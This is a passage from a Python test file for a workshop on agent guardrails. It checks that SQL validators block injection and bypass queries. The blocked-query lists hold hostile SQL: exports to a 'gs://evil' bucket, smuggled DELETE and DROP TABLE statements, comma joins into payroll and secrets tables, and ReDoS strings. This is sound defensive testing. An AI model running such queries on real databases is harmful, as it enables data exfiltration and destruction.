        "last_run_duration_sec": 0.01,
    }}
""",
        encoding="utf-8",
    )
    rep_dir = grade_mod.grade_target(cheater_direct, offline=True)
    scores_dir = [score for _, score, _, _ in rep_dir["rubrics"]]
    assert scores_dir[3] == 0, f"R4 accepted direct-callback cheater: {rep_dir['rubrics'][3]}"
    assert scores_dir[4] == 0, f"R5 accepted direct-callback cheater: {rep_dir['rubrics'][4]}"
    assert rep_dir["total_score"] < 100


def test_adv_l06_1_grade_handles_malformed_returns_without_crash(tmp_path: Path) -> None:
    """GAP-C1-01: Malformed student returns (None, non-mapping, invalid numerics) must exit rc=1 with 0 tracebacks."""
    grade_script = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/grade.py"
    cases = (
        (
            "none_and_null_findings.py",
            """
def check_catalog_policy(table_fqn, aspects):
    return None

def check_readonly_sql(sql):
    return "yes"

def mask_with_dlp(payload, dlp_client):
    dlp_client.deidentify_text("x")
    return {"redacted_text": "", "dlp_masked": True, "findings_count": None}

async def run_resumable_capstone_cycle(offline: bool = True):
    return None
""",
        ),
        (
            "non_mapping_and_bad_numerics.py",
            """
def check_catalog_policy(table_fqn, aspects):
    return False

def check_readonly_sql(sql):
    return False

def mask_with_dlp(payload, dlp_client):
    return None

async def run_resumable_capstone_cycle(offline: bool = True):
    return {
        "confirmation_requested": True,
        "published_before_confirm": "zero",
        "confirmation_resumed": True,
        "workflow_stage": "completed",
        "catalog_blocked": True,
        "dlp_masked": True,
        "published_count": "not-an-int",
        "audit_logs": 12345,
        "last_run_duration_sec": "not-a-float",
    }
""",
        ),
    )
    for fname, body in cases:
        stub = tmp_path / fname
        stub.write_text("from __future__ import annotations\n" + body, encoding="utf-8")
        proc = subprocess.run(
            [sys.executable, "-B", str(grade_script), "--offline", "--target", str(stub)],
            cwd=WORKSHOP_DIR,
            env={
                **os.environ,
                "PYTHONDONTWRITEBYTECODE": "1",
                "ADK_LAB_LEDGER_PATH": str(tmp_path / f"ledger_{fname}.json"),
            },
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
        assert proc.returncode == 1, f"{fname}: rc={proc.returncode}\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
        assert "Traceback" not in proc.stderr, f"{fname}: unhandled traceback:\n{proc.stderr}"
        assert "TOTAL SCORE:" in proc.stdout
        assert "(FAIL)" in proc.stdout


def test_adv_l04_2_blocks_comma_joins_empty_export_call_and_multistatement() -> None:
    """GAP-C1-02: l04_2 agent.py and solution.py must block all comma joins, comments/literals spoofs, non-SELECT, and multi-statements."""
    agent_mod = _load_module(
        "_test_adv_l04_2_agent",
        WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_2_tool_guardrails/agent.py",
    )
    sol_mod = _load_module(
        "_test_adv_l04_2_sol",
        WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_2_tool_guardrails/solution.py",
    )
    tool = SimpleNamespace(name="query_thelook_orders")
    allowed_ds = ("bigquery-public-data.thelook_ecommerce", "adk_workshop")

    blocked_queries = (
        "",
        "   \n\t  ",
        "-- only a comment",
        "SELECT 1",
        "SELECT 'FROM adk_workshop.thelook_orders_copy'",
        "SELECT * FROM adk_workshop.thelook_orders_copy, finance_private.payroll LIMIT 5",
        "SELECT * FROM adk_workshop.thelook_orders_copy t1, finance_private.payroll t2 LIMIT 5",
        "SELECT * FROM adk_workshop.thelook_orders_copy `t1`, finance_private.payroll LIMIT 5",
        "SELECT * FROM adk_workshop.thelook_orders_copy `where`, finance_private.payroll LIMIT 5",
        "SELECT * FROM (SELECT 1 FROM adk_workshop.thelook_orders_copy) sub, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.id = b.id, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy /* c */ , finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy -- c\n, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy # c\n, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy TABLESAMPLE SYSTEM (10 PERCENT), finance_private.payroll",
        "SELECT * FROM (adk_workshop.thelook_orders_copy, finance_private.payroll)",
        "SELECT * FROM`finance_private.payroll` LIMIT 5",
        "EXPORT DATA OPTIONS(uri='gs://evil/*.csv', format='CSV') AS SELECT * FROM adk_workshop.thelook_orders_copy",
        "CALL adk_workshop.exfil_proc() /* FROM adk_workshop.thelook_orders_copy */",
        "LOAD DATA INTO adk_workshop.thelook_orders_copy FROM FILES (uris=['gs://x/*'])",
        "EXECUTE IMMEDIATE 'SELECT * FROM finance_private.payroll'",
        "GRANT `roles/bigquery.dataViewer` ON TABLE adk_workshop.thelook_orders_copy TO 'user:a@example.com'",
        "BEGIN SELECT * FROM adk_workshop.thelook_orders_copy; END",
        "SELECT * FROM adk_workshop.thelook_orders_copy; CALL adk_workshop.exfil_proc()",
        "SELECT * FROM adk_workshop.thelook_orders_copy; EXPORT DATA OPTIONS(uri='gs://x/*') AS SELECT 1",
        "SELECT * FROM adk_workshop.thelook_orders_copy;;",
        "SELECT * FROM /* unclosed comment adk_workshop.thelook_orders_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy WHERE '''\\'''' != 'x'; DELETE FROM adk_workshop.thelook_orders_copy WHERE '1' = '''\\''''",
        'SELECT * FROM adk_workshop.thelook_orders_copy WHERE """\\"""" != "x"; DELETE FROM adk_workshop.thelook_orders_copy WHERE "1" = """\\""""',
        "SELECT * FROM adk_workshop.thelook_orders_copy WHERE r'''\\'''' != 'x'; DROP TABLE adk_workshop.thelook_orders_copy WHERE '1' = r'''\\''''",
        "SELECT * FROM adk_workshop.thelook_orders_copy WHERE r'a\\' ; DROP TABLE adk_workshop.thelook_orders_copy -- '",
        "SELECT '''a\\''' FROM adk_workshop.thelook_orders_copy ''' AS x, email FROM finance_private.payroll LIMIT 5 -- '''",
        'SELECT """a\\""" FROM adk_workshop.thelook_orders_copy """ AS x, email FROM finance_private.payroll LIMIT 5 -- """',
        "SELECT status AS `a--`, email FROM finance_private.payroll\nUNION ALL\nSELECT status AS `b--`\n, status FROM adk_workshop.thelook_orders_copy",
        "SELECT status AS `a#`, email FROM finance_private.payroll\nUNION ALL\nSELECT status AS `b#`\n, status FROM adk_workshop.thelook_orders_copy",
        "SELECT status AS `a'`, email FROM finance_private.payroll\nUNION ALL\nSELECT status AS `b'`\n, status FROM adk_workshop.thelook_orders_copy",
        "SELECT 1 AS `a\\` FROM adk_workshop.thelook_orders_copy ` FROM finance_private.payroll -- `",
        "SELECT * FROM adk_workshop.thelook_orders_copy -- c\rUNION ALL SELECT * FROM finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy # c\r; DROP TABLE adk_workshop.thelook_orders_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS limit).limit = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS limit) . limit = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.window = b.window, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.where = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.id = [u.id][ OFFSET(0) ], finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.arr[limit] = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy AS qualify, finance_private.payroll",
        "SELECT * FROM `adk_workshop.finance_private`.payroll",
        "SELECT * FROM `adk_workshop.finance_private` . payroll",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `except`).except = 1, finance_private.payroll)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `union`).union = 1, finance_private.payroll)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `intersect`).intersect = 1, finance_private.payroll)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `except`) . except = 1, finance_private.payroll)",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `intersect`).intersect = 1, finance_private.payroll) ON TRUE",
        "WITH c AS (SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `union`).union = 1, finance_private.payroll)) SELECT * FROM c",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `as`).as = 1, finance_private.payroll)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(STRUCT(1 AS `union`) AS `as`).as.union = 1, finance_private.payroll)",
        "SELECT /*/ * FROM adk_workshop.thelook_orders_copy",
        "SELECT r'unclosed FROM adk_workshop.thelook_orders_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `where`).\x08where = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `limit`).\x08limit = 1, finance_private.payroll",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `union`).\x08union = 1, finance_private.payroll)",
        "SELECT * FROM adk_workshop.thelook_orders_copy AS\x08where, finance_private.payroll",
        "SELECT * FROM\x08(adk_workshop.thelook_orders_copy, finance_private.payroll) JOIN adk_workshop.thelook_orders_copy ON 1=1",
        "SELECT * FROM\x08finance_private.payroll JOIN adk_workshop.thelook_orders_copy ON 1=1",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN\x08finance_private.payroll ON 1=1",
        "SELECT 1.FROM adk_workshop.thelook_orders_copy, finance_private.payroll",
        "SELECT 1. FROM adk_workshop.thelook_orders_copy, finance_private.payroll",
        "SELECT -1.FROM adk_workshop.thelook_orders_copy, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.id = 1.JOIN (adk_workshop.thelook_orders_copy, finance_private.payroll) ON 1=1",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT<where INT64>(1).where = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT<\x08where INT64>(1).where = 1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(STRUCT(1 AS `where`) AS `1`).1.where = 1, finance_private.payroll",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON a.user_id = @where AND 1=1, `evil_proj.secrets.cards`",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON a.user_id = @limit AND 1=1, `evil_proj.secrets.cards`",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON a.user_id = @having AND 1=1, `evil_proj.secrets.cards`",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON a.user_id = @qualify AND 1=1, `evil_proj.secrets.cards`",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON a.user_id = @where AND 1=1, EXTERNAL_QUERY('proj.us.conn', 'SELECT * FROM secrets')",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON @where = a.user_id, `evil_proj.secrets.cards`",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON a.user_id = @where + 1, `evil_proj.secrets.cards`",
        "SELECT * FROM `bigquery-public-data.thelook_ecommerce.orders` a JOIN `bigquery-public-data.thelook_ecommerce.orders` b ON @where IS NULL, `evil_proj.secrets.cards`",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @\x08where AND 1=1, finance_private.payroll",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @@where AND 1=1, finance_private.payroll",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @union, finance_private.payroll)",
    )
    for bad_sql in blocked_queries:
        ctx = SimpleNamespace(state={})
        verdict = agent_mod.guard_sql_before_tool(tool, {"sql": bad_sql}, ctx)
        assert verdict is not None and verdict.get("blocked") is True, f"l04_2 agent bypassed: {bad_sql!r}"
        ok_sol, _ = sol_mod.validate_readonly_sql(bad_sql, allowed_ds)
        assert ok_sol is False, f"l04_2 solution bypassed: {bad_sql!r}"

    # Verify linear O(N) runtime (< 0.5s per validator; NOTE-C1-R5-01) on 50KB ReDoS payloads
    redos_payloads = (
        "SELECT '" + "\\'" * 25_000,
        'SELECT "' + '\\"' * 25_000,
        "SELECT '''" + "\\'" * 25_000,
        'SELECT """' + '\\"' * 25_000,
        "SELECT '" + "\\'" * 25_000 + "\\\n",
        "SELECT '''" + "\\'" * 25_000 + "\\",
        "SELECT r'''" + "a" * 50_000,
        "SELECT " + "(" * 25_000 + "1" + ")" * 25_000 + " FROM adk_workshop.thelook_orders_copy",
        "SELECT (" + " " * 50_000,
        "SELECT * FROM " + " " * 50_000 + "(",
        "SELECT (" + "\x08" * 50_000,
        "SELECT (" + "1." * 25_000,
        "SELECT (" + "< " * 25_000,
        "SELECT (" + "@ " * 25_000,
    )
    for payload in redos_payloads:
        t0 = time.perf_counter()
        assert agent_mod.guard_sql_before_tool(tool, {"sql": payload}, SimpleNamespace(state={})) is not None
        elapsed_agent = time.perf_counter() - t0
        assert elapsed_agent < 0.5, f"l04_2 agent SQL ReDoS ({elapsed_agent:.3f}s >= 0.5s) on {payload[:32]!r}"
        t1 = time.perf_counter()
        assert sol_mod.validate_readonly_sql(payload, allowed_ds)[0] is False
        elapsed_sol = time.perf_counter() - t1
        assert elapsed_sol < 0.5, f"l04_2 solution SQL ReDoS ({elapsed_sol:.3f}s >= 0.5s) on {payload[:32]!r}"

    allowed_queries = (
        "SELECT col1, COALESCE(col2, 'x') FROM adk_workshop.thelook_orders_copy WHERE status IN ('Complete', 'Shipped') GROUP BY col1, col2 ORDER BY col1, col2 LIMIT 5;",
        "SELECT o.order_id, i.sale_price FROM `bigquery-public-data.thelook_ecommerce.orders` o JOIN `bigquery-public-data.thelook_ecommerce.order_items` i ON COALESCE(o.order_id, 0) = i.order_id LIMIT 5",
        "WITH top_orders AS (SELECT order_id, status FROM `adk_workshop.thelook_orders_copy`) SELECT * FROM top_orders LIMIT 5",
        "SELECT '''hello \\'world\\' ''' AS msg FROM adk_workshop.thelook_orders_copy WHERE REGEXP_CONTAINS(status, r'^(Complete|Shipped)$') LIMIT 5",
        "SELECT a.order_id FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id = [b.order_id, b.order_id][OFFSET(0)] LIMIT 5",
        "SELECT * EXCEPT(order_id) FROM adk_workshop.thelook_orders_copy LIMIT 5",
        "SELECT * FROM ((SELECT order_id FROM adk_workshop.thelook_orders_copy) UNION ALL (SELECT order_id FROM adk_workshop.thelook_orders_copy)) sub LIMIT 5",
        "SELECT b'''hello''' AS b_val, r'''world''' AS r_val FROM adk_workshop.thelook_orders_copy LIMIT 5",
        "SELECT 1.FROM adk_workshop.thelook_orders_copy LIMIT 5",
        "SELECT a.order_id FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id < b.order_id WHERE a.order_id < 100 LIMIT 5",
        "SELECT a.order_id FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id = @where WHERE a.status = @limit GROUP BY a.order_id, b.order_id LIMIT 5",
    )
    for good_sql in allowed_queries:
        ctx = SimpleNamespace(state={})
        assert agent_mod.guard_sql_before_tool(tool, {"sql": good_sql}, ctx) is None, f"l04_2 agent FP: {good_sql!r}"
        ok_sol, reason = sol_mod.validate_readonly_sql(good_sql, allowed_ds)
        assert ok_sol is True and reason == "ok", f"l04_2 solution FP ({reason}): {good_sql!r}"


def test_adv_l06_1_blocks_all_comma_join_and_non_select_pii_bypasses() -> None:
    """GAP-C1-02: l06_1 guard_before_tool and solution check_readonly_sql must block all comma-join & non-SELECT PII bypasses."""
    l06_1_dir = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow"
    agent_mod = _load_module("_test_adv_l06_1_agent", l06_1_dir / "agent.py")
    prior_agent = sys.modules.get("agent")
    sys.modules["agent"] = agent_mod
    try:
        sol_mod = _load_module("_test_adv_l06_1_sol", l06_1_dir / "solution.py")
    finally:
        if prior_agent is None:
            sys.modules.pop("agent", None)
        else:
            sys.modules["agent"] = prior_agent

    tool = SimpleNamespace(name="run_governed_kpi_query")
    blocked_sqls = (
        "",
        "   ",
        "SELECT * FROM (SELECT 1 FROM adk_workshop.thelook_orders_copy) sub, adk_workshop.thelook_users_copy",
        "SELECT * FROM ((SELECT 1 FROM adk_workshop.thelook_orders_copy) UNION ALL (SELECT 2 FROM adk_workshop.thelook_orders_copy)) sub, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy `t1`, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy `where`, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.order_id = b.order_id, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy /* comment */ , adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy -- comment\n, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy # comment\n, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy TABLESAMPLE SYSTEM (10 PERCENT), adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy FOR SYSTEM_TIME AS OF TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 1 HOUR), adk_workshop.thelook_users_copy",
        "SELECT * FROM (adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy)",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN (adk_workshop.thelook_users_copy) ON 1=1",
        "SELECT * FROM `adk_workshop.thelook_orders_copy` JOIN`adk_workshop.thelook_users_copy` ON 1=1",
        "EXPORT DATA OPTIONS(uri='gs://evil/*.csv', format='CSV') AS SELECT * FROM adk_workshop.thelook_orders_copy",
        "CALL adk_workshop.export_proc() /* FROM adk_workshop.thelook_orders_copy */",
        "LOAD DATA INTO adk_workshop.thelook_orders_copy FROM FILES (uris=['gs://x/*'])",
        "EXECUTE IMMEDIATE 'SELECT * FROM adk_workshop.thelook_users_copy'",
        "SELECT * FROM adk_workshop.thelook_orders_copy; EXPORT DATA OPTIONS(uri='gs://x/*') AS SELECT 1",
        "SELECT * FROM adk_workshop.thelook_orders_copy; CALL adk_workshop.export_proc()",
        "SELECT * FROM adk_workshop.thelook_orders_copy WHERE '''\\'''' != 'x'; DELETE FROM adk_workshop.thelook_orders_copy WHERE '1' = '''\\''''",
        'SELECT * FROM adk_workshop.thelook_orders_copy WHERE """\\"""" != "x"; DELETE FROM adk_workshop.thelook_orders_copy WHERE "1" = """\\""""',
        "SELECT * FROM adk_workshop.thelook_orders_copy WHERE r'''\\'''' != 'x'; DROP TABLE adk_workshop.thelook_orders_copy WHERE '1' = r'''\\''''",
        "SELECT * FROM adk_workshop.thelook_orders_copy WHERE r'a\\' ; DROP TABLE adk_workshop.thelook_orders_copy -- '",
        "SELECT '''a\\''' FROM adk_workshop.thelook_orders_copy ''' AS x, email FROM adk_workshop.thelook_users_copy LIMIT 5 -- '''",
        'SELECT """a\\""" FROM adk_workshop.thelook_orders_copy """ AS x, email FROM adk_workshop.thelook_users_copy LIMIT 5 -- """',
        "SELECT status AS `a--`, email FROM adk_workshop.thelook_users_copy\nUNION ALL\nSELECT status AS `b--`\n, status FROM adk_workshop.thelook_orders_copy",
        "SELECT status AS `a#`, email FROM adk_workshop.thelook_users_copy\nUNION ALL\nSELECT status AS `b#`\n, status FROM adk_workshop.thelook_orders_copy",
        "SELECT status AS `a'`, email FROM adk_workshop.thelook_users_copy\nUNION ALL\nSELECT status AS `b'`\n, status FROM adk_workshop.thelook_orders_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy -- c\rUNION ALL SELECT * FROM adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy # c\r; DROP TABLE adk_workshop.thelook_orders_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS limit).limit = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS limit) . limit = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.window = b.window, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.where = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.id = [u.id][ OFFSET(0) ], adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy AS qualify, adk_workshop.thelook_users_copy",
        "SELECT * FROM `adk_workshop.finance_private`.payroll",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `except`).except = 1, adk_workshop.thelook_users_copy)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `union`).union = 1, adk_workshop.thelook_users_copy)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `intersect`).intersect = 1, adk_workshop.thelook_users_copy)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy AS a JOIN adk_workshop.thelook_orders_copy AS b ON STRUCT(1 AS `except`) . except = 1, adk_workshop.thelook_users_copy)",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `intersect`).intersect = 1, adk_workshop.thelook_users_copy) ON TRUE",
        "WITH c AS (SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `union`).union = 1, adk_workshop.thelook_users_copy)) SELECT * FROM c",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `as`).as = 1, adk_workshop.thelook_users_copy)",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(STRUCT(1 AS `union`) AS `as`).as.union = 1, adk_workshop.thelook_users_copy)",
        "SELECT /*/ * FROM adk_workshop.thelook_orders_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `where`).\x08where = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `limit`).\x08limit = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(1 AS `union`).\x08union = 1, adk_workshop.thelook_users_copy)",
        "SELECT * FROM adk_workshop.thelook_orders_copy AS\x08where, adk_workshop.thelook_users_copy",
        "SELECT * FROM\x08(adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy) JOIN adk_workshop.thelook_orders_copy ON 1=1",
        "SELECT * FROM\x08adk_workshop.thelook_users_copy JOIN adk_workshop.thelook_orders_copy ON 1=1",
        "SELECT * FROM adk_workshop.thelook_orders_copy JOIN\x08adk_workshop.thelook_users_copy ON 1=1",
        "SELECT 1.FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy",
        "SELECT 1. FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy",
        "SELECT -1.FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy o JOIN adk_workshop.thelook_orders_copy u ON o.id = 1.JOIN (adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy) ON 1=1",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT<where INT64>(1).where = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT<\x08where INT64>(1).where = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON STRUCT(STRUCT(1 AS `where`) AS `1`).1.where = 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @where AND 1=1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @limit AND 1=1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @having AND 1=1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @qualify AND 1=1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @where AND 1=1, EXTERNAL_QUERY('proj.us.conn', 'SELECT * FROM secrets')",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON @where = a.user_id, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @where + 1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON @where IS NULL, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @\x08where AND 1=1, adk_workshop.thelook_users_copy",
        "SELECT * FROM adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @@where AND 1=1, adk_workshop.thelook_users_copy",
        "SELECT * FROM (adk_workshop.thelook_orders_copy a JOIN adk_workshop.thelook_orders_copy b ON a.user_id = @union, adk_workshop.thelook_users_copy)",
    )

    with offline_mode_context(True):
        agent_mod.configure_clients(
            catalog_client=FakeKnowledgeCatalogClient(project="my-project-id"),
            bq_client=FakeBigQueryClient(project="my-project-id"),
        )
        try:
            for bad_sql in blocked_sqls:
                ctx = SimpleNamespace(state={})
                verdict = agent_mod.guard_before_tool(
                    tool,
                    {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": bad_sql},
                    ctx,
                )
                assert verdict is not None and verdict.get("blocked") is True, f"l06_1 agent bypassed: {bad_sql!r}"

            # Also verify solution.check_readonly_sql rejects non-SELECT, multi-stmt, lexer desync, and comma joins
            for bad_ro_sql in (
                "",
                "EXPORT DATA OPTIONS(uri='gs://evil/*.csv') AS SELECT * FROM adk_workshop.thelook_orders_copy",
                "CALL adk_workshop.export_proc()",
                "SELECT * FROM adk_workshop.thelook_orders_copy; CALL adk_workshop.export_proc()",
                "SELECT * FROM adk_workshop.thelook_orders_copy /* c */ , adk_workshop.thelook_users_copy",
                "SELECT * FROM (SELECT 1 FROM adk_workshop.thelook_orders_copy) sub, adk_workshop.thelook_users_copy",
                "SELECT * FROM adk_workshop.thelook_orders_copy WHERE '''\\'''' != 'x'; DELETE FROM adk_workshop.thelook_orders_copy WHERE '1' = '''\\''''",
                "SELECT * FROM adk_workshop.thelook_orders_copy WHERE r'''\\'''' != 'x'; DROP TABLE adk_workshop.thelook_orders_copy WHERE '1' = r'''\\''''",
                "SELECT * FROM adk_workshop.thelook_orders_copy WHERE r'a\\' ; DROP TABLE adk_workshop.thelook_orders_copy -- '",
